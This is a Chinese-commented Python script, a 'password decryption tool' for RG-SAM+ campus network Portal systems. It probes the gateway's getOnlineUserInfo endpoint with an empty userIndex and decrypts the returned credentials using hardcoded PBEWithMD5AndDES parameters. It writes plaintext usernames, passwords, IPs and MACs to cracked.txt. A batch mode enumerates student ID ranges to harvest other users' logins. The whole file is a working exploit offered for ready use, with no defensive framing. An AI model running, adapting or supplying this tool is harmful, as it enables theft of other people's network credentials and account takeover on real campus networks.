#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
校园网 Portal 密码解密工具 v5
================================

功能：
  1. 自动模式（推荐）: 自动检测网关上的 RG-SAM+ Portal 接口 → dump 密码
  2. 手动模式: 指定目标 IP / 加密串 / URL
  3. 批量模式: 枚举账号范围

依赖:
  pip install pyDes

用法:
  双击运行 / python decode.py      自动检测网关并 dump 密码
  python decode.py -t <IP>         指定 Portal 服务器 IP
  python decode.py <hex> [<hex>]   直接解密 hex 密文
  python decode.py <selfUrl>       解析 selfUrl
  python decode.py batch <URL> <start> <end>  批量枚举

原理:
  RG-SAM+ Portal 认证系统的 getOnlineUserInfo 接口在 userIndex 为空时
  返回当前在线用户的加密凭据（PBEWithMD5AndDES），密钥参数全部硬编码，
  可还原为明文密码。

  自动检测网关上是否存在该接口，存在则直接利用。

算法参数（全部硬编码，全国 RG-SAM+ 通用）:
  - PBE密钥: "12"
  - Salt: \\xc7\\x73\\x21\\x8c\\x7e\\xc8\\xee\\x99（固定）
  - 迭代次数: 20（固定）
"""

import json
import os
import re
import subprocess
import sys
import time
import urllib.parse
import urllib.request
from hashlib import md5

# ============ PBE 解密参数（全部硬编码） ============

SALT = b'\xc7\x73\x21\x8c\x7e\xc8\xee\x99'
ITERATIONS = 20
PBE_KEY = '12'

# ============ 运行时配置 ============

REQUEST_TIMEOUT = 5
USER_AGENT = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"
KNOWN_MD5_PREFIX = "a3b6ed816d5bce0e2e3fa59d7fc84c7f"  # userIndex 固定前缀

# RG-SAM+ Portal 接口探测路径
PORTAL_PROBE_PATH = "/eportal/InterFace.do?method=getOnlineUserInfo"


# ==================== 网关自动检测 ====================

def detect_gateway() -> str | None:
    """
    自动检测当前网络的默认网关（IPv4）.
    
    支持:
      - Windows: Get-NetRoute / route print / ipconfig
      - Linux/macOS: ip route / route -n
    
    Returns:
        网关 IP 字符串，检测失败返回 None
    """
    # --- Windows: Get-NetRoute ---
    try:
        out = subprocess.check_output(
            ["powershell", "-NoProfile", "-Command",
             "Get-NetRoute -DestinationPrefix '0.0.0.0/0' | Select-Object -First 1 -ExpandProperty NextHop"],
            timeout=5, text=True, stderr=subprocess.DEVNULL
        ).strip()
        if out and re.match(r'^\d+\.\d+\.\d+\.\d+$', out):
            return out
    except Exception:
        pass

    # --- Windows: route print ---
    try:
        out = subprocess.check_output(["route", "print", "0.0.0.0"],
                                       timeout=5, text=True, stderr=subprocess.DEVNULL)
        for line in out.splitlines():
            if line.strip().startswith("0.0.0.0"):
                parts = line.split()
                if len(parts) >= 3 and re.match(r'^\d+\.\d+\.\d+\.\d+$', parts[2]):
                    return parts[2]
    except Exception:
        pass

    # --- Linux: ip route ---
    try:
        out = subprocess.check_output(["ip", "route", "show", "default"],
                                       timeout=5, text=True, stderr=subprocess.DEVNULL)
        m = re.search(r'default via (\d+\.\d+\.\d+\.\d+)', out)
        if m:
            return m.group(1)
    except Exception:
        pass

    # --- Linux/macOS: route -n ---
    try:
        out = subprocess.check_output(["route", "-n"], timeout=5,
                                       text=True, stderr=subprocess.DEVNULL)
        for line in out.splitlines():
            if line.strip().startswith("0.0.0.0"):
                parts = line.split()
                if len(parts) >= 2 and re.match(r'^\d+\.\d+\.\d+\.\d+$', parts[1]):
                    return parts[1]
    except Exception:
        pass

    return None


def probe_portal(ip: str, port: int = 80) -> str | None:
    """
    探测指定 IP 是否为 RG-SAM+ Portal 服务器.
    
    尝试请求 getOnlineUserInfo 接口，判断返回是否符合预期。
    
    Args:
        ip: 目标 IP
        port: 端口 (默认 80)
    
    Returns:
        成功时返回完整基础 URL，失败返回 None
    """
    base = f"http://{ip}:{port}"
    url = f"{base}{PORTAL_PROBE_PATH}"
    
    try:
        req = urllib.request.Request(url, headers={'User-Agent': USER_AGENT})
        with urllib.request.urlopen(req, timeout=REQUEST_TIMEOUT) as resp:
            body = resp.read().decode('utf-8', errors='replace')
            
            # 判断是否返回了 Portal 正常响应
            # 包含 result 字段 = Portal 接口
            if '"result"' in body or '"success"' in body:
                return base
    except Exception:
        pass
    
    return None


def scan_for_portal() -> str | None:
    """
    扫描当前网络中的 RG-SAM+ Portal 服务器.
    
    探测顺序:
      1. 默认网关（最有可能）
      2. 网关 + 8080 端口
    
    Returns:
        Portal 基础 URL，未找到返回 None
    """
    print("[*] 扫描当前网络中的 Portal 服务器...")
    
    gateway = detect_gateway()
    if gateway:
        print(f"[*] 检测到默认网关: {gateway}")
        
        # 优先探测网关端口 80
        result = probe_portal(gateway, 80)
        if result:
            print(f"[+] 网关 {gateway} 发现 RG-SAM+ Portal!")
            return result
        
        # 尝试 8080
        result = probe_portal(gateway, 8080)
        if result:
            print(f"[+] 网关 {gateway}:8080 发现 RG-SAM+ Portal!")
            return result
        
        print("[-] 网关上未发现 Portal 接口")
    else:
        print("[-] 无法检测默认网关")
        print("[*] 请使用 -t <IP> 手动指定 Portal 服务器")
    
    return None


# ==================== PBE 解密核心 ====================

def _derive_key() -> tuple[bytes, bytes]:
    """
    PBKDF1 密钥派生 (PBEWithMD5AndDES).
    返回 (DES_Key_8bytes, DES_IV_8bytes).
    """
    h = md5()
    h.update(PBE_KEY.encode())
    h.update(SALT)
    result = h.digest()
    for _ in range(1, ITERATIONS):
        h = md5()
        h.update(result)
        result = h.digest()
    return result[:8], result[8:]


def decrypt_pbe(hex_str: str) -> str:
    """
    PBEWithMD5AndDES 解密（依赖 pyDes）.
    
    Args:
        hex_str: hex 编码的 PBE 密文
    
    Returns:
        明文字符串
    """
    try:
        from pyDes import des, CBC
    except ImportError:
        print("[-] 需要 pyDes: pip install pyDes")
        sys.exit(1)

    key, iv = _derive_key()
    encrypted = bytes.fromhex(hex_str)
    ciph = des(key, CBC, iv)
    raw = ciph.decrypt(encrypted)
    pad = raw[-1]
    return raw[:-pad].decode('utf-8')


# ==================== 网络工具 ====================

def http_get(url: str, timeout: int = REQUEST_TIMEOUT) -> tuple[bool, str]:
    """
    通用 GET 请求。
    
    Returns:
        (成功?, 响应文本 或 错误信息)
    """
    req = urllib.request.Request(url, headers={'User-Agent': USER_AGENT})
    try:
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            body = resp.read().decode('utf-8', errors='replace')
            return True, body
    except Exception as e:
        return False, str(e)


def check_network() -> bool:
    """检测外网连通性（多目标探测）"""
    print("[*] 检查网络连通性...")
    for target in [
        "http://connect.rom.miui.com/generate_204",
        "http://www.baidu.com",
        "http://114.114.114.114",
    ]:
        ok, _ = http_get(target, timeout=3)
        if ok:
            print("[+] 外网连通\n")
            return True
    print("[-] 外网不通（可能未登录）\n")
    return False


# ==================== 核心逻辑 ====================

def parse_selfurl(selfurl: str) -> tuple[str | None, str | None]:
    """
    从 selfUrl 提取并解密 name/password.
    """
    qs = urllib.parse.parse_qs(urllib.parse.urlparse(selfurl).query)
    name_enc = qs.get('name', [''])[0]
    pwd_enc  = qs.get('password', [''])[0]

    if not name_enc or not pwd_enc:
        print("[-] selfUrl 中没有 name 或 password 参数")
        return None, None

    def _try_decrypt(label: str, data: str) -> str | None:
        if not re.match(r'^[0-9a-fA-F]+$', data):
            print(f"[-] {label} 含非 hex 字符: {repr(data)}（可能被 URL 截断）")
            return None
        try:
            return decrypt_pbe(data)
        except Exception as e:
            print(f"[-] {label} 解密失败: {e}")
            return None

    name = _try_decrypt("name_enc", name_enc)
    pwd  = _try_decrypt("pwd_enc",  pwd_enc)
    return name, pwd


def dump_user_info(data: dict) -> tuple[str | None, str | None]:
    """展示用户信息并解密密码，保存到 cracked.txt"""
    if not data:
        return None, None

    print("=" * 50)
    print("用户信息")

    fields = [
        ('result',   '状态'),
        ('userName', '用户'),
        ('userId',   '账号'),
        ('userIp',   'IP'),
        ('userMac',  'MAC'),
        ('userGroup','用户组'),
        ('service',  '服务'),
    ]
    for key, label in fields:
        val = data.get(key)
        if val and str(val).strip():
            print(f"  {label}: {val}")

    selfurl = data.get('selfUrl', '')
    if not selfurl:
        print("\n[-] 响应中没有 selfUrl")
        return None, None

    print("\n[*] 正在解密...")
    name, pwd = parse_selfurl(selfurl)

    if name and pwd:
        try:
            ip  = data.get('userIp', '')
            mac = data.get('userMac', '')
            with open('cracked.txt', 'a', encoding='utf-8') as f:
                f.write(f"{name}\t{pwd}\t{ip}\t{mac}\n")
            print("\n[OK] 解密成功！")
            print(f"  账号: {name}")
            print(f"  密码: {pwd}")
            print(f"  IP:   {ip}")
            print("=" * 50)
            print("[+] 已保存到 cracked.txt")
        except Exception as e:
            print(f"\n[OK] 解密成功！")
            print(f"  账号: {name}")
            print(f"  密码: {pwd}")
            print(f"[!] 无法保存文件: {e}")
        return name, pwd
    else:
        print("[-] 解密失败（selfUrl 参数可能被截断）")
        return None, None


def build_userindex(ip: str, student_id: str = "") -> str:
    """构造 userIndex 字符串"""
    if student_id:
        return f"{KNOWN_MD5_PREFIX}_{ip}_{student_id}"
    return f"{KNOWN_MD5_PREFIX}_{ip}"


# ==================== 自动模式 ====================

def auto_dump(target_ip: str | None = None):
    """
    自动模式：检测网关 → 发现 Portal → 请求接口 → 解密
    
    Args:
        target_ip: 可选，指定 Portal IP，不指定则自动检测
    """
    if target_ip:
        print(f"\n[*] 指定目标: {target_ip}")
        portal_base = f"http://{target_ip}"
    else:
        # 自动检测网关
        detected = scan_for_portal()
        if not detected:
            print("\n[-] 未找到 Portal 服务器")
            print("[*] 请确认当前网络是校园网环境")
            print("[*] 或使用 -t <IP> 手动指定服务器地址")
            return
        portal_base = detected
        target_ip = portal_base.replace("http://", "").split(":")[0]

    # 检测外网连通性
    online = check_network()

    # 请求 getOnlineUserInfo 接口
    url = f"{portal_base}{PORTAL_PROBE_PATH}&userIndex="
    print(f"[*] 请求接口...")
    ok, body = http_get(url, timeout=REQUEST_TIMEOUT)
    if not ok:
        print(f"[-] 接口不可达: {body}")
        return

    # 解析 JSON
    try:
        data = json.loads(body)
    except json.JSONDecodeError:
        print(f"[-] JSON 解析失败\n原始响应:\n{body[:300]}")
        return

    # 检查是否有在线用户
    if "用户可能已下线" in str(data) or data.get("result") != "success":
        print("[-] 当前没有在线用户")
        print("[*] 连接校园网并登录后再试，或使用 -u <userIndex> 指定用户")
        return

    # 解密展示
    dump_user_info(data)


# ==================== 批量枚举 ====================

def batch_enum(base_url: str, start_id: int, end_id: int, user_ip: str):
    """
    批量枚举账号范围
    
    Args:
        base_url: getOnlineUserInfo 基础 URL
        start_id: 起始账号
        end_id:   结束账号
        user_ip:  构造 userIndex 用的 IP
    """
    if not user_ip:
        print("[-] 批量模式需要指定 IP，使用 -i <IP> 参数")
        return

    print(f"[*] 批量枚举: {start_id} -> {end_id} | IP: {user_ip}")
    found = 0

    for sid in range(start_id, end_id + 1):
        student_id = str(sid)
        ui = build_userindex(user_ip, student_id)
        url = f"{base_url}&userIndex={urllib.parse.quote(ui)}"

        ok, body = http_get(url, timeout=REQUEST_TIMEOUT)
        if ok:
            try:
                data = json.loads(body)
                if data and 'userName' in data:
                    found += 1
                    print(f"\n[+] 账号 {student_id} 命中")
                    dump_user_info(data)
            except json.JSONDecodeError:
                pass

        time.sleep(1.5)

    print(f"\n[*] 枚举完成，共找到 {found} 条记录")


# ==================== CLI ====================

def print_banner():
    print("=" * 50)
    print("  RG-SAM+ Portal 密码解密工具 v5")
    print("  自动检测网关 → 发现接口 → 解密密码")
    print("=" * 50)


def print_usage():
    print("用法:")
    print("  decode.py                         自动检测网关并 dump 密码")
    print("  decode.py -t <IP>                 指定目标 Portal 服务器")
    print("  decode.py <hex> [<hex>]           直接解密 hex 密文")
    print("  decode.py <selfUrl>               解析 selfUrl")
    print("  decode.py <URL> [-u <userIndex>]  请求接口并解密")
    print("  decode.py batch <URL> <start> <end> [-i <IP>]  批量枚举")


def pause_exit():
    """暂停（防止双击时 CMD 自动关闭）"""
    print("\n按回车键退出...")
    try:
        input()
    except:
        pass


def main():
    # 处理 stdout 编码
    try:
        if sys.stdout.encoding and sys.stdout.encoding.upper() not in ('UTF-8', 'UTF8'):
            sys.stdout.reconfigure(encoding='utf-8')
    except Exception:
        pass

    # 无参数 → 自动模式
    if len(sys.argv) < 2 or sys.argv[1] in ('-h', '--help', '/?'):
        print_banner()
        if len(sys.argv) < 2:
            auto_dump()
        else:
            print_usage()
        pause_exit()
        return

    args = sys.argv[1:]
    target_ip = None
    batch_ip = None

    # 解析 -t <IP>
    if '-t' in args:
        idx = args.index('-t')
        if idx + 1 < len(args):
            target_ip = args[idx + 1]
            args = args[:idx] + args[idx + 2:]

    # 解析 -i <IP> (batch 模式用)
    if '-i' in args:
        idx = args.index('-i')
        if idx + 1 < len(args):
            batch_ip = args[idx + 1]
            args = args[:idx] + args[idx + 2:]

    # batch 模式
    if args and args[0] == 'batch' and len(args) >= 4:
        base_url, start, end = args[1], int(args[2]), int(args[3])
        batch_enum(base_url, start, end, batch_ip or "")
        return

    # 指定了 -t IP → 直接自动扫描
    if target_ip:
        auto_dump(target_ip=target_ip)
        pause_exit()
        return

    # 两个 hex 参数 → 直接解密
    if len(args) >= 2 and not args[0].startswith('http'):
        name_enc, pwd_enc = args[0], args[1]
        try:
            name = decrypt_pbe(name_enc)
            pwd  = decrypt_pbe(pwd_enc)
            print("\n[OK] 解密结果:")
            print(f"  账号: {name}")
            print(f"  密码: {pwd}")
        except Exception as e:
            print(f"[-] 解密失败: {e}")
        pause_exit()
        return

    # URL 模式
    if not args:
        print("[-] 缺少 URL 参数")
        print_usage()
        pause_exit()
        return
    url = args[0]
    user_index = None

    if '-u' in args:
        idx = args.index('-u')
        if idx + 1 < len(args):
            user_index = args[idx + 1]

    parsed = urllib.parse.urlparse(url)
    qs = urllib.parse.parse_qs(parsed.query)
    if not user_index:
        user_index = qs.get('userIndex', [None])[0]

    if user_index:
        sep = '&' if '?' in url else '?'
        full_url = url if 'userIndex=' in url else f"{url}{sep}userIndex={urllib.parse.quote(user_index)}"
    else:
        full_url = url

    if 'InterFace.do' in full_url:
        ok, body = http_get(full_url, timeout=10)
        if ok:
            try:
                data = json.loads(body)
                dump_user_info(data)
            except json.JSONDecodeError:
                print(f"[-] JSON 解析失败:\n{body[:300]}")
        else:
            print(f"[-] 请求失败: {body}")
    else:
        name, pwd = parse_selfurl(full_url)
        if name and pwd:
            print("\n[OK] 解密结果:")
            print(f"  账号: {name}")
            print(f"  密码: {pwd}")

    pause_exit()


if __name__ == '__main__':
    main()
